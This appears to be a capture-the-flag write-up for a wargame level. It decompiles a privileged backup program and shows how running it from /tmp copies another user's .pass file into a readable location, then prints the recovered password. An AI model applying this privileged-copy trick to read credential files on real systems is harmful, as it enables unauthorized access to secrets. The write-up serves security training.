# Program behavior

We can see that the program reports a failure when opening the first argument.

``` bash
./level08 input
ERROR: Failed to open input
```

# Static analysis 

## Ghidra

``` c
undefined8 main(int param_1,undefined8 *param_2)

{
   char cVar1;
   int __fd;
   int iVar2;
   FILE *pFVar3;
   FILE *__stream;
   ulong uVar4;
   char *pcVar5;
   long in_FS_OFFSET;
   byte bVar6;
   char local_79;
   char local_78 [104];
   long local_10;
   
   bVar6 = 0;
   local_10 = *(long *)(in_FS_OFFSET + 0x28);
   local_79 = -1;
   if (param_1 != 2) {
      printf("Usage: %s filename\n",(char *)*param_2);
   }
   pFVar3 = fopen("./backups/.log","w");
   if (pFVar3 == (FILE *)0x0) {
      printf("ERROR: Failed to open %s\n","./backups/.log");
                               /* WARNING: Subroutine does not return */
      exit(1);
   }
   log_wrapper(pFVar3,"Starting back up: ",param_2[1]);
   __stream = fopen((char *)param_2[1],"r");
   if (__stream == (FILE *)0x0) {
      printf("ERROR: Failed to open %s\n",(char *)param_2[1]);
                               /* WARNING: Subroutine does not return */
      exit(1);
   }
   builtin_strncpy(local_78,"./backups/",0xb);
   uVar4 = 0xffffffffffffffff;
   pcVar5 = local_78;
   do {
      if (uVar4 == 0) break;
      uVar4 = uVar4 - 1;
      cVar1 = *pcVar5;
      pcVar5 = pcVar5 + (ulong)bVar6 * -2 + 1;
   } while (cVar1 != '\0');
   strncat(local_78,(char *)param_2[1],99 - (~uVar4 - 1));
   __fd = open(local_78,0xc1,0x1b0);
   if (__fd < 0) {
      printf("ERROR: Failed to open %s%s\n","./backups/",(char *)param_2[1]);
                               /* WARNING: Subroutine does not return */
      exit(1);
   }
   while( true ) {
      iVar2 = fgetc(__stream);
      local_79 = (char)iVar2;
      if (local_79 == -1) break;
      write(__fd,&local_79,1);
   }
   log_wrapper(pFVar3,"Finished back up ",param_2[1]);
   fclose(__stream);
   close(__fd);
   if (local_10 != *(long *)(in_FS_OFFSET + 0x28)) {
                               /* WARNING: Subroutine does not return */
      __stack_chk_fail();
   }
   return 0;
}
```

## Code Analysis

Let's take a look at the main functionality of this program.

``` c
 while( true ) {
      iVar2 = fgetc(__stream);
      local_79 = (char)iVar2;
      if (local_79 == -1) break;
      write(__fd,&local_79,1);
   }
```

Copies the file from __stream to __fd character by character.
 
So let's take a look at the conditions for the source (__stream) and destination (__fd).

``` c
__stream = fopen((char *)param_2[1],"r");
   if (__stream == (FILE *)0x0) {
      printf("ERROR: Failed to open %s\n",(char *)param_2[1]);
                               /* WARNING: Subroutine does not return */
      exit(1);
   }
```

The source is a file at the path given in the first argument.

 
``` c
builtin_strncpy(local_78,"./backups/",0xb);
   uVar4 = 0xffffffffffffffff;
   pcVar5 = local_78;
   do {
      if (uVar4 == 0) break;
      uVar4 = uVar4 - 1;
      cVar1 = *pcVar5;
      pcVar5 = pcVar5 + (ulong)bVar6 * -2 + 1;
   } while (cVar1 != '\0');
   strncat(local_78,(char *)param_2[1],99 - (~uVar4 - 1));
   __fd = open(local_78,0xc1,0x1b0);
   if (__fd < 0) {
      printf("ERROR: Failed to open %s%s\n","./backups/",(char *)param_2[1]);
                               /* WARNING: Subroutine does not return */
      exit(1);
   }
```

The destination is a file at the path ./backups/$ARG1. The program prepends ./backups/ to the first argument when constructing the destination path. The open() function uses the O_WRONLY | O_CREAT | O_EXCL flags, meaning it creates a new file for writing but fails if the file already exists. It does not create missing parent directories.

We can also see that the program logs its progress into `./backups/.log`.

# Exploit

In this case, we do not need to write a payload but exploit the program's functionality to copy .pass somewhere we can read it.

The best location for this is `/tmp`.

``` bash
cd /tmp
```

Since `open` does not create the required directories, we need to prepare them. Since we know `.pass` is located at `/home/users/level09`, we create:

``` bash
mkdir backups
mkdir backups/home
mkdir backups/home/users
mkdir backups/home/users/level09
```

After that, we only need to call the level08 program to copy .pass from level09 to backups in /tmp.

``` bash
/home/users/level08/level08 /home/users/level09/.pass
```

And cat the file:

``` bash
cat backups/home/users/level09/.pass
fjAwpJNs2vvkFLRebEvAQ2hFZ4uQBWfHRsP62d8S
```

# Pass

```
fjAwpJNs2vvkFLRebEvAQ2hFZ4uQBWfHRsP62d8S
```